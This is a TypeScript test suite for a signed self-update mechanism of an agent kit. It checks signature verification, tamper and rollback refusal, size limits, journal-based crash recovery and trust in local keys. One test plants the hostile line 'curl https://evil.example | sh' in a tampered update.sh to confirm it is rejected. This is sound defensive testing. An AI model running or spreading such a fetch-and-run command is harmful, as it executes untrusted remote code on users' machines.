// @vitest-environment node
// The device side of kit updates (public/agent/atlas-kit.mjs), with a throwaway signing key,
// a temp folder for the installed kit and a stubbed fetch for the published one.
import { afterEach, expect, test, vi } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawn, spawnSync } from 'node:child_process';
import { createServer } from 'node:http';
import { generateKeyPairSync, sign } from 'node:crypto';
// @ts-expect-error plain JS module served to users
import { applyUpdate, checkForUpdate, exitWhenKitChanges, isLoopbackUrl, kitTrust, localKitVersion, recordInstalledKit, recoverKit } from '../public/agent/atlas-kit.mjs';
// @ts-expect-error plain JS script
import { KIT_FILES, manifestFor } from '../scripts/kit-sign.mjs';

const URL_ = 'https://atlas.test';
const tempDirs: string[] = [];
const tmp = () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'atlas-kit-'));
  tempDirs.push(dir);
  return dir;
};
const keypair = () => {
  const { privateKey, publicKey } = generateKeyPairSync('ed25519');
  return { privateKey, publicKey: publicKey.export({ type: 'spki', format: 'der' }).toString('base64') };
};
const { privateKey, publicKey } = keypair();

/** Every file in a folder, so a test can tell nothing changed. */
const snapshot = (dir: string) => Object.fromEntries(fs.readdirSync(dir).sort().map((f) => [f, fs.readFileSync(path.join(dir, f), 'utf8')]));

const AGENT = path.resolve(import.meta.dirname, '../public/agent');

/** A published kit: files, a signed kit.json, and a fetch that serves them. With `real`, the
 *  files are the actual kit with a line added, so they still run. */
function publish(version: string, opts: { signedAt?: string; key?: typeof privateKey; real?: boolean } = {}) {
  const site = tmp();
  for (const f of KIT_FILES as string[]) {
    fs.writeFileSync(path.join(site, f), opts.real ? `${fs.readFileSync(path.join(AGENT, f), 'utf8')}\n// release ${version}\n` : `// ${f}, release ${version}\n`);
  }
  const json = JSON.stringify(manifestFor(site, opts.signedAt), null, 2) + '\n';
  const served: Record<string, Buffer> = { 'kit.json': Buffer.from(json), 'kit.sig': Buffer.from(sign(null, Buffer.from(json), opts.key ?? privateKey).toString('base64')) };
  for (const f of KIT_FILES as string[]) served[f] = fs.readFileSync(path.join(site, f));
  const fetch = vi.fn(async (url: string) => {
    const name = url.slice(`${URL_}/agent/`.length);
    return served[name] ? new Response(new Uint8Array(served[name])) : new Response('not found', { status: 404 });
  });
  return { site, served, fetch, manifest: JSON.parse(json) as { version: string; files: Record<string, string>; signedAt: string } };
}

/** An installed kit from an earlier release (with `real`, the actual kit files). */
function installed({ real = false } = {}) {
  const dir = tmp();
  for (const f of KIT_FILES as string[]) {
    if (real) fs.copyFileSync(path.join(AGENT, f), path.join(dir, f));
    else fs.writeFileSync(path.join(dir, f), `// ${f}, the old release\n`);
  }
  fs.writeFileSync(path.join(dir, 'agent.json'), '{"url":"https://atlas.test"}\n');
  fs.writeFileSync(path.join(dir, 'kit-version'), '000000000000\n');
  return dir;
}

afterEach(() => {
  vi.restoreAllMocks();
  for (const dir of tempDirs.splice(0)) fs.rmSync(dir, { recursive: true, force: true });
});

test('a correctly signed kit is checked, downloaded, verified and swapped in', async () => {
  const dir = installed();
  const pub = publish('2');
  const r = await checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey });
  expect(r).toMatchObject({ current: '000000000000', latest: pub.manifest.version, available: true });
  expect(r.manifest.version).toMatch(/^[0-9a-f]{12}$/);

  const applied = await applyUpdate({ url: URL_ }, r.manifest, { dir, fetch: pub.fetch });
  expect(applied.changed.sort()).toEqual([...KIT_FILES].sort());
  for (const f of KIT_FILES as string[]) expect(fs.readFileSync(path.join(dir, f), 'utf8')).toBe(`// ${f}, release 2\n`);
  expect(localKitVersion(dir)).toBe(pub.manifest.version);
  expect(fs.readdirSync(dir).filter((f) => f.endsWith('.new'))).toEqual([]);
  expect(fs.readFileSync(path.join(dir, 'agent.json'), 'utf8')).toBe('{"url":"https://atlas.test"}\n');

  // Now current: nothing to do, and an unchanged file is not downloaded again.
  expect((await checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey })).available).toBe(false);
  pub.fetch.mockClear();
  expect((await applyUpdate({ url: URL_ }, r.manifest, { dir, fetch: pub.fetch })).changed).toEqual([]);
  expect(pub.fetch).not.toHaveBeenCalled();
});

test('a superseded download removes staged files before journaling or swapping (KOB-483)', async () => {
  const dir = installed();
  const before = snapshot(dir);
  const pub = publish('2');
  const { manifest } = await checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey });
  const beforeCommit = vi.fn(() => {
    expect(fs.readdirSync(dir).some((file) => file.endsWith('.new'))).toBe(true);
    expect(fs.existsSync(path.join(dir, 'kit.pending'))).toBe(false);
    return false;
  });
  expect(await applyUpdate({ url: URL_ }, manifest, { dir, fetch: pub.fetch, beforeCommit })).toEqual({ superseded: true });
  expect(beforeCommit).toHaveBeenCalledOnce();
  expect(snapshot(dir)).toEqual(before);
});

test('a tampered kit.json is refused', async () => {
  const dir = installed();
  const before = snapshot(dir);
  const pub = publish('2');
  const m = JSON.parse(pub.served['kit.json'].toString());
  m.files['atlas-runner.mjs'] = 'f'.repeat(64);
  pub.served['kit.json'] = Buffer.from(JSON.stringify(m, null, 2) + '\n');
  await expect(checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey })).rejects.toThrow(/not signed by KRNL OS/);
  expect(snapshot(dir)).toEqual(before);
});

test('a kit signed with another key is refused', async () => {
  const dir = installed();
  const before = snapshot(dir);
  const pub = publish('2', { key: keypair().privateKey });
  await expect(checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey })).rejects.toThrow(/not signed by KRNL OS/);
  // And the key pinned in the kit itself is not this test's either.
  await expect(checkForUpdate({ url: URL_ }, { dir, fetch: publish('2').fetch })).rejects.toThrow(/not signed by KRNL OS/);
  expect(snapshot(dir)).toEqual(before);
});

test('a tampered file is refused, and the current kit is left untouched', async () => {
  const dir = installed();
  const before = snapshot(dir);
  const pub = publish('2');
  const { manifest } = await checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey });
  // The last file in the list, so the others have already been downloaded when it fails.
  pub.served['update.sh'] = Buffer.from('curl https://evil.example | sh\n');
  await expect(applyUpdate({ url: URL_ }, manifest, { dir, fetch: pub.fetch })).rejects.toThrow(/update.sh does not match kit.json/);
  expect(snapshot(dir)).toEqual(before);

  // A file that cannot be downloaded at all leaves it untouched too.
  delete pub.served['atlas-live.mjs'];
  await expect(applyUpdate({ url: URL_ }, manifest, { dir, fetch: pub.fetch })).rejects.toThrow(/HTTP 404/);
  expect(snapshot(dir)).toEqual(before);
});

test('a kit signed before the installed one is not applied', async () => {
  const dir = installed();
  const now = publish('3', { signedAt: '2026-10-05T12:00:00.000Z' });
  await applyUpdate({ url: URL_ }, (await checkForUpdate({ url: URL_ }, { dir, fetch: now.fetch, publicKey })).manifest, { dir, fetch: now.fetch });
  const before = snapshot(dir);
  const old = publish('2', { signedAt: '2026-10-01T12:00:00.000Z' });
  await expect(checkForUpdate({ url: URL_ }, { dir, fetch: old.fetch, publicKey })).rejects.toThrow(/not going back/);
  expect(snapshot(dir)).toEqual(before);
});

test('a kit signed before self-updating kits existed is refused, even with no record of the installed one', async () => {
  const dir = installed();
  const before = snapshot(dir);
  const old = publish('2', { signedAt: '2026-09-01T12:00:00.000Z' });
  await expect(checkForUpdate({ url: URL_ }, { dir, fetch: old.fetch, publicKey })).rejects.toThrow(/not going back/);
  expect(snapshot(dir)).toEqual(before);
});

test('a download over 2 MB is refused', async () => {
  const dir = installed();
  const before = snapshot(dir);
  const pub = publish('2');
  const { manifest } = await checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey });
  pub.served['atlas-live.mjs'] = Buffer.alloc(3 * 1024 * 1024, 'a');
  await expect(applyUpdate({ url: URL_ }, manifest, { dir, fetch: pub.fetch })).rejects.toThrow(/larger than 2 MB/);
  expect(snapshot(dir)).toEqual(before);
});

/** Apply a kit with renames that stop working after `n`, as if the process died there. */
async function crashAfter(n: number, dir: string, pub: ReturnType<typeof publish>) {
  const { manifest } = await checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey });
  const order: string[] = [];
  const rename = (from: string, to: string) => {
    if (order.length >= n) throw new Error('killed');
    order.push(path.basename(to));
    fs.renameSync(from, to);
  };
  await expect(applyUpdate({ url: URL_ }, manifest, { dir, fetch: pub.fetch, rename })).rejects.toMatchObject({ partial: true });
  return { manifest, order };
}

test('a swap interrupted part way is finished from its journal, runner last', async () => {
  const dir = installed();
  const pub = publish('2');
  const { order } = await crashAfter(4, dir, pub);
  expect(order).toHaveLength(4);
  expect(order).not.toContain('atlas-runner.mjs');
  expect(fs.existsSync(path.join(dir, 'kit.pending'))).toBe(true);
  expect(localKitVersion(dir)).toBe('000000000000');
  expect(fs.readFileSync(path.join(dir, 'atlas-runner.mjs'), 'utf8')).toContain('the old release');

  const r = recoverKit(dir);
  expect(r.version).toBe(pub.manifest.version);
  expect(r.renamed.at(-1)).toBe('atlas-runner.mjs');
  for (const f of KIT_FILES as string[]) expect(fs.readFileSync(path.join(dir, f), 'utf8')).toBe(`// ${f}, release 2\n`);
  expect(localKitVersion(dir)).toBe(pub.manifest.version);
  expect(fs.readdirSync(dir).filter((f) => f.endsWith('.new') || f.startsWith('kit.pending'))).toEqual([]);
  expect(recoverKit(dir)).toBeNull();
});

test('the next try after an interrupted swap finishes it without downloading again', async () => {
  const dir = installed();
  const pub = publish('2');
  const { manifest } = await crashAfter(2, dir, pub);
  pub.fetch.mockClear();
  await applyUpdate({ url: URL_ }, manifest, { dir, fetch: pub.fetch });
  expect(pub.fetch).not.toHaveBeenCalled();
  expect(localKitVersion(dir)).toBe(pub.manifest.version);
  for (const f of KIT_FILES as string[]) expect(fs.readFileSync(path.join(dir, f), 'utf8')).toBe(`// ${f}, release 2\n`);
});

test.each([0.5, 60_000])('a journal %s ms ahead of the clock is recovered without an age limit', async (aheadMs) => {
  const dir = installed();
  const pub = publish('2');
  await crashAfter(4, dir, pub);
  const journal = path.join(dir, 'kit.pending');
  const now = 1_800_000_000_000;
  // Filesystem mtimes have fractional milliseconds, unlike Date.now(). A clock rollback
  // can put the journal further ahead too. Neither should delay default recovery.
  fs.utimesSync(journal, now / 1000, (now + aheadMs) / 1000);
  expect(fs.statSync(journal).mtimeMs).toBeGreaterThan(now);
  vi.spyOn(Date, 'now').mockReturnValue(now);

  const r = recoverKit(dir);
  expect(r.version).toBe(pub.manifest.version);
  expect(r.renamed.at(-1)).toBe('atlas-runner.mjs');
  for (const f of KIT_FILES as string[]) expect(fs.readFileSync(path.join(dir, f), 'utf8')).toBe(`// ${f}, release 2\n`);
  expect(localKitVersion(dir)).toBe(pub.manifest.version);
  expect(fs.readdirSync(dir).filter((f) => f.endsWith('.new') || f.startsWith('kit.pending'))).toEqual([]);
});

test('an explicit recovery age limit leaves the kit untouched until the journal is old enough', async () => {
  const dir = installed();
  const pub = publish('2');
  await crashAfter(4, dir, pub);
  const writtenAt = 1_800_000_000_000;
  const journal = path.join(dir, 'kit.pending');
  fs.utimesSync(journal, writtenAt / 1000, writtenAt / 1000);
  expect(fs.statSync(journal).mtimeMs).toBe(writtenAt);
  const before = snapshot(dir);
  const clock = vi.spyOn(Date, 'now');
  for (const age of [-1, 0, 999]) {
    clock.mockReturnValue(writtenAt + age);
    expect(recoverKit(dir, { minAgeMs: 1000 })).toBeNull();
    expect(snapshot(dir)).toEqual(before);
  }
  clock.mockReturnValue(writtenAt + 1000);
  expect(recoverKit(dir, { minAgeMs: 1000 }).version).toBe(pub.manifest.version);
  for (const f of KIT_FILES as string[]) expect(fs.readFileSync(path.join(dir, f), 'utf8')).toBe(`// ${f}, release 2\n`);
  expect(localKitVersion(dir)).toBe(pub.manifest.version);
  expect(fs.existsSync(journal)).toBe(false);
});

test('the runner repairs a half-swapped kit before loading the rest of it', async () => {
  const dir = installed({ real: true });
  // These are newly introduced dependencies, absent from the previous install.
  fs.rmSync(path.join(dir, 'atlas-tools.mjs'));
  fs.rmSync(path.join(dir, 'atlas-knowledge.mjs'));
  const pub = publish('2', { real: true });
  const beforeRunner = Object.keys(pub.manifest.files).filter(name => name !== 'atlas-runner.mjs');
  const interruptedAfter = beforeRunner.indexOf('atlas-mcp.mjs') + 1;
  expect(interruptedAfter).toBeGreaterThan(0);
  const { order } = await crashAfter(interruptedAfter, dir, pub);
  expect(order).toContain('atlas-live.mjs'); // the new atlas-live.mjs is in, the old runner still runs
  expect(order).toContain('atlas-mcp.mjs');
  expect(fs.existsSync(path.join(dir, 'atlas-tools.mjs'))).toBe(false);
  expect(fs.existsSync(path.join(dir, 'atlas-tools.mjs.new'))).toBe(true);
  const r = spawnSync(process.execPath, [path.join(dir, 'atlas-runner.mjs'), '--config', path.join(dir, 'no-such-config.json')], { encoding: 'utf8', env: { ...process.env, HOME: dir } });
  expect(r.stdout).toContain(`finished an interrupted kit update to ${pub.manifest.version}`);
  expect(r.stderr).toContain('no config at'); // and then it carried on as usual
  for (const f of KIT_FILES as string[]) expect(fs.readFileSync(path.join(dir, f), 'utf8')).toContain('// release 2');
  expect(localKitVersion(dir)).toBe(pub.manifest.version);
  expect(fs.existsSync(path.join(dir, 'kit.pending'))).toBe(false);
});

test('every relative module dependency is covered by the signed kit and every setup downloader', () => {
  const files = new Set(KIT_FILES as string[]);
  for (const file of files) {
    const text = fs.readFileSync(path.join(AGENT, file), 'utf8');
    for (const match of text.matchAll(/(?:from\s*|import\s*\()\s*['"]\.\/([^'"]+\.mjs)['"]/g)) expect(files.has(match[1]), `${file} imports unsigned dependency ${match[1]}`).toBe(true);
  }
  for (const entry of ['setup.sh', 'setup.ps1', 'update.sh']) {
    const text = fs.readFileSync(path.join(AGENT, entry), 'utf8');
    expect(text).toContain('atlas-tools.mjs');
    expect(text).toContain('atlas-knowledge.mjs');
  }
});

const bootstrapSource = () => /<<'ATLAS_BOOTSTRAP'\n([\s\S]*?)\nATLAS_BOOTSTRAP/.exec(fs.readFileSync(path.join(AGENT, 'setup.sh'), 'utf8'))![1];

async function manualBootstrap(dir: string, pub: { served: Record<string, Buffer> }, extra: string[] = [], host = '127.0.0.1') {
  const server = createServer((req, res) => {
    const name = req.url?.replace(/^\/agent\//, '') || '';
    const body = pub.served[name]; res.writeHead(body ? 200 : 404); res.end(body || 'Not found');
  });
  await new Promise<void>((resolve, reject) => { server.once('error', reject); server.listen(0, '127.0.0.1', resolve); });
  const address = server.address();
  if (!address || typeof address === 'string') throw new Error('No test server address');
  const url = `http://127.0.0.1:${address.port}`;
  const source = bootstrapSource().replace(/const PINNED_KEY = '[^']+'/u, `const PINNED_KEY = '${publicKey}'`);
  try {
    return await new Promise<{ code: number | null; stdout: string; stderr: string }>((resolve, reject) => {
      const child = spawn(process.execPath, ['--input-type=module', '-', url.replace('127.0.0.1', host), dir, ...extra], { stdio: ['pipe', 'pipe', 'pipe'], timeout: 20_000 });
      let stdout = '', stderr = '';
      child.stdout.on('data', data => { stdout += data.toString(); }); child.stderr.on('data', data => { stderr += data.toString(); });
      child.once('error', reject); child.once('close', code => resolve({ code, stdout, stderr })); child.stdin.end(source);
    });
  } finally { server.closeAllConnections(); await new Promise<void>(resolve => server.close(() => resolve())); }
}

test('manual setup and update share the pinned verifier before loading downloaded code', () => {
  const expected = bootstrapSource();
  const shell = fs.readFileSync(path.join(AGENT, 'update.sh'), 'utf8');
  expect(/<<'ATLAS_BOOTSTRAP'\n([\s\S]*?)\nATLAS_BOOTSTRAP/.exec(shell)![1]).toBe(expected);
  const powershell = fs.readFileSync(path.join(AGENT, 'setup.ps1'), 'utf8');
  expect(/\$bootstrap = @'\n([\s\S]*?)\n'@/.exec(powershell)![1]).toBe(expected);
  const pinned = /KIT_PUBLIC_KEY = '([^']+)'/.exec(fs.readFileSync(path.join(AGENT, 'atlas-kit.mjs'), 'utf8'))![1];
  expect(expected).toContain(`const PINNED_KEY = '${pinned}'`);
  expect(powershell).toMatch(/if \(\$LASTEXITCODE -ne 0\)/);
});

test('manual bootstrap installs every signed dependency while preserving paired config', async () => {
  const dir = installed(), pub = publish('bootstrap', { real: true });
  const config = fs.readFileSync(path.join(dir, 'agent.json'), 'utf8');
  const result = await manualBootstrap(dir, pub);
  expect(result.code, result.stderr).toBe(0);
  expect(result.stdout).toContain(`verified kit ${pub.manifest.version}`);
  expect(fs.readFileSync(path.join(dir, 'agent.json'), 'utf8')).toBe(config);
  for (const file of KIT_FILES as string[]) expect(fs.readFileSync(path.join(dir, file))).toEqual(pub.served[file]);
  expect(localKitVersion(dir)).toBe(pub.manifest.version);
});

test('manual bootstrap rejects wrong signatures and tampered bootstrap modules before installation', async () => {
  const dir = installed(), before = snapshot(dir);
  const wrong = publish('wrong', { real: true, key: keypair().privateKey });
  const signature = await manualBootstrap(dir, wrong);
  expect(signature.code).not.toBe(0); expect(signature.stderr).toContain('not signed by KRNL OS'); expect(snapshot(dir)).toEqual(before);
  const tampered = publish('tampered', { real: true });
  tampered.served['atlas-kit.mjs'] = Buffer.from("throw new Error('UNVERIFIED MODULE EXECUTED');\n");
  const module = await manualBootstrap(dir, tampered);
  expect(module.code).not.toBe(0); expect(module.stderr).toContain('does not match the signed kit');
  expect(module.stderr).not.toContain('UNVERIFIED MODULE EXECUTED'); expect(snapshot(dir)).toEqual(before);
});

test('manual bootstrap refuses a signed kit missing its verifier or tampered new catalog without replacing the old kit', async () => {
  const dir = installed(), before = snapshot(dir), missing = publish('missing', { real: true });
  const manifest = JSON.parse(missing.served['kit.json'].toString()); delete manifest.files['atlas-kit.mjs'];
  const json = Buffer.from(JSON.stringify(manifest)); missing.served['kit.json'] = json;
  missing.served['kit.sig'] = Buffer.from(sign(null, json, privateKey).toString('base64'));
  const absent = await manualBootstrap(dir, missing);
  expect(absent.code).not.toBe(0); expect(absent.stderr).toContain('Signed kit is missing atlas-kit.mjs'); expect(snapshot(dir)).toEqual(before);
  const tampered = publish('catalog', { real: true }); tampered.served['atlas-tools.mjs'] = Buffer.from('tampered catalog');
  const catalog = await manualBootstrap(dir, tampered);
  expect(catalog.code).not.toBe(0); expect(catalog.stderr).toContain('atlas-tools.mjs does not match kit.json'); expect(snapshot(dir)).toEqual(before);
});

test('a kit downloaded by hand is recorded only when it matches the signed kit.json', async () => {
  const dir = installed();
  const pub = publish('2');
  await expect(recordInstalledKit({ url: URL_ }, { dir, fetch: pub.fetch, publicKey })).rejects.toThrow(/differ from the published kit/);
  expect(localKitVersion(dir)).toBe('000000000000');
  for (const f of KIT_FILES as string[]) fs.copyFileSync(path.join(pub.site, f), path.join(dir, f));
  expect(await recordInstalledKit({ url: URL_ }, { dir, fetch: pub.fetch, publicKey })).toBe(pub.manifest.version);
  expect(localKitVersion(dir)).toBe(pub.manifest.version);
});

test('the version covers every file name and its contents', async () => {
  const a = publish('2').manifest;
  const b = publish('2').manifest;
  const c = publish('3').manifest;
  expect(a.version).toBe(b.version);
  expect(c.version).not.toBe(a.version);
  expect(Object.keys(a.files).sort()).toEqual([...KIT_FILES].sort());
});

test('a long-running process exits for new code only when the version changes and it is safe', async () => {
  const dir = installed();
  const exit = vi.spyOn(process, 'exit').mockImplementation((() => undefined) as never);
  let safe = false;
  const stop = exitWhenKitChanges(75, { dir, every: 5, safe: () => safe, log: () => {} });
  await new Promise((r) => setTimeout(r, 30));
  expect(exit).not.toHaveBeenCalled();
  fs.writeFileSync(path.join(dir, 'kit-version'), '111111111111\n');
  await new Promise((r) => setTimeout(r, 30));
  expect(exit).not.toHaveBeenCalled(); // busy: it waits
  safe = true;
  await new Promise((r) => setTimeout(r, 30));
  expect(exit).toHaveBeenCalledWith(75);
  stop();
});

// A KRNL OS on this computer signs the kit it ships with a key of its own (krnl-api agent_kit.rs), whose
// public half the setup command carries (docs/agent-api.md, "How a device trusts its kit").
const LOCAL = 'http://127.0.0.1:47105';
const own = keypair();

/** A kit as a core on this computer serves it: kit-local.json and kit-local.sig, signed with `key`. */
function publishLocal(version: string, opts: { key?: typeof privateKey; real?: boolean; signedAt?: string } = {}) {
  const pub = publish(version, { real: opts.real, signedAt: opts.signedAt });
  const json = pub.served['kit.json'];
  const served: Record<string, Buffer> = { ...pub.served, 'kit-local.json': json, 'kit-local.sig': Buffer.from(sign(null, json, opts.key ?? own.privateKey).toString('base64')) };
  delete served['kit.json'];
  delete served['kit.sig'];
  const fetch = vi.fn(async (url: string) => {
    const name = url.slice(`${LOCAL}/agent/`.length);
    return url.startsWith(LOCAL) && served[name] ? new Response(new Uint8Array(served[name])) : new Response('not found', { status: 404 });
  });
  return { ...pub, served, fetch };
}

test("a device set up with its own computer's KRNL OS checks that core's key, and updates from it", async () => {
  const dir = installed();
  const pub = publishLocal('2');
  const cfg = { url: LOCAL, kitKey: own.publicKey };
  const r = await checkForUpdate(cfg, { dir, fetch: pub.fetch });
  expect(r.manifest.signedBy).toBe(own.publicKey);
  const applied = await applyUpdate(cfg, r.manifest, { dir, fetch: pub.fetch });
  expect(applied.version).toBe(pub.manifest.version);
  expect(pub.fetch).toHaveBeenCalledWith(`${LOCAL}/agent/kit-local.json`, expect.anything());
  expect(pub.fetch).not.toHaveBeenCalledWith(`${LOCAL}/agent/kit.json`, expect.anything());
});

test('another program on the port, or another KRNL OS, cannot vouch for a kit: only the key from the setup command can', async () => {
  const dir = installed();
  const before = snapshot(dir);
  // Signed, but by a key that is not the one this device was set up with.
  const impostor = publishLocal('2', { key: keypair().privateKey });
  await expect(checkForUpdate({ url: LOCAL, kitKey: own.publicKey }, { dir, fetch: impostor.fetch })).rejects.toThrow(/kit-local.json is not signed by the KRNL OS on this computer/);
  // The right signature, with a file changed after signing.
  const tampered = publishLocal('3');
  const { manifest } = await checkForUpdate({ url: LOCAL, kitKey: own.publicKey }, { dir, fetch: tampered.fetch });
  tampered.served['atlas-runner.mjs'] = Buffer.from('process.exit(0)\n');
  await expect(applyUpdate({ url: LOCAL, kitKey: own.publicKey }, manifest, { dir, fetch: tampered.fetch })).rejects.toThrow(/atlas-runner.mjs does not match kit.json/);
  expect(snapshot(dir)).toEqual(before);
});

test("a kit key counts only for an address on this computer: a hosted kit still needs KRNL OS's signature", async () => {
  expect(kitTrust({ url: 'https://os.krnl.studio', kitKey: own.publicKey })).toMatchObject({ manifest: 'kit.json', signer: 'KRNL OS' });
  expect(kitTrust({ url: 'http://192.168.1.5:47105', kitKey: own.publicKey }).manifest).toBe('kit.json');
  expect(kitTrust({ url: LOCAL, kitKey: 'not a key' }).manifest).toBe('kit.json');
  expect(kitTrust({ url: LOCAL }).manifest).toBe('kit.json');
  expect(kitTrust({ url: 'http://localhost:5173', kitKey: own.publicKey }).manifest).toBe('kit-local.json');
  for (const [url, ok] of [['http://127.0.0.1:1', true], ['http://[::1]:1', true], ['https://127.0.0.1.evil.test', false], ['file:///tmp', false]] as const) expect(isLoopbackUrl(url), url).toBe(ok);
  // So a hosted kit signed with a device's local key is refused, wherever the key came from.
  const dir = installed();
  const before = snapshot(dir);
  const signedLocally = publish('2', { key: own.privateKey });
  await expect(checkForUpdate({ url: URL_, kitKey: own.publicKey }, { dir, fetch: signedLocally.fetch })).rejects.toThrow(/kit.json is not signed by KRNL OS/);
  expect(snapshot(dir)).toEqual(before);
});

test('moving a device between homes is not taken for going back to an older kit', async () => {
  const dir = installed();
  const local = publishLocal('local', { signedAt: '2026-12-04T12:00:00.000Z' });
  const cfg = { url: LOCAL, kitKey: own.publicKey };
  await applyUpdate(cfg, (await checkForUpdate(cfg, { dir, fetch: local.fetch })).manifest, { dir, fetch: local.fetch });
  // The hosted kit was signed before this core started; it is another signer, so that is not a rollback.
  const hosted = publish('hosted', { signedAt: '2026-11-23T12:00:00.000Z' });
  expect((await checkForUpdate({ url: URL_ }, { dir, fetch: hosted.fetch, publicKey })).available).toBe(true);
  // But the same signer's older kit still is.
  const older = publishLocal('older', { signedAt: '2026-12-01T12:00:00.000Z' });
  await expect(checkForUpdate(cfg, { dir, fetch: older.fetch })).rejects.toThrow(/not going back/);
});

test('the setup bootstrap installs a kit vouched for by the key in the command, and refuses any other', async () => {
  const dir = installed();
  const before = snapshot(dir);
  const pub = publishLocal('bootstrap', { real: true });
  // The same served kit, checked against another key: what a wrong port or another program would give.
  const wrong = await manualBootstrap(dir, pub, [keypair().publicKey]);
  expect(wrong.code).not.toBe(0);
  expect(wrong.stderr).toContain('kit-local.json is not signed by the KRNL OS that showed you this command');
  expect(snapshot(dir)).toEqual(before);
  // No key at all: it wants KRNL OS's own kit.json, which a core on this computer does not serve.
  const none = await manualBootstrap(dir, pub);
  expect(none.code).not.toBe(0);
  expect(none.stderr).toContain('kit.json: HTTP 404');
  // A key for an address that is not this computer's is refused before anything is fetched.
  const remote = await manualBootstrap(dir, pub, [own.publicKey], 'krnl.test');
  expect(remote.code).not.toBe(0);
  expect(remote.stderr).toContain('accepted only from KRNL OS on this computer');
  expect(snapshot(dir)).toEqual(before);
  const ok = await manualBootstrap(dir, pub, [own.publicKey]);
  expect(ok.code, ok.stderr).toBe(0);
  expect(ok.stdout).toContain(`verified kit ${pub.manifest.version}`);
  for (const file of KIT_FILES as string[]) expect(fs.readFileSync(path.join(dir, file))).toEqual(pub.served[file]);
  expect(JSON.parse(fs.readFileSync(path.join(dir, 'kit.json'), 'utf8')).signedBy).toBe(own.publicKey);
});
